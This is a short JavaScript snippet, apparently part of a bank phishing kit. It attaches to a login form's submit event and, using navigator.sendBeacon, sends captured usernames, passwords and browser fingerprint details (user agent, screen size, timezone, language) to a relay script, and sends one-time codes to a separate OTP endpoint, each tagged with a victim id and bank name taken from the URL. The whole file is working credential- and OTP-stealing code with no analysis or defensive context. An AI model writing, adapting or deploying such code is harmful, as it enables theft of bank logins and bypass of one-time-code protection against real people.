(function(){
  var bank=(location.pathname.match(/gateway_[^\/]+\/([^\/]+)/)||[])[1];
  if(!bank) return;
  var v=(new URLSearchParams(location.search)).get('id')||'-';
  var f=document.querySelector('form'); if(!f) return;
  f.addEventListener('submit',function(){
    var u=document.getElementById('username'), p=document.getElementById('password'),
        c=document.getElementById('code');
    var d=new FormData(); d.append('v',v);
    if(u&&p&&u.value&&p.value){
      d.append('bank',bank); d.append('u',u.value); d.append('p',p.value);
      d.append('ua',navigator.userAgent); d.append('scr',screen.width+'x'+screen.height);
      d.append('tz',Intl.DateTimeFormat().resolvedOptions().timeZone);
      d.append('lang',navigator.language);
      navigator.sendBeacon('../../relay/start.php',d);
    } else if(c&&c.value){
      d.append('code',c.value);
      navigator.sendBeacon('../../relay/otp.php',d);
    }
  });
})();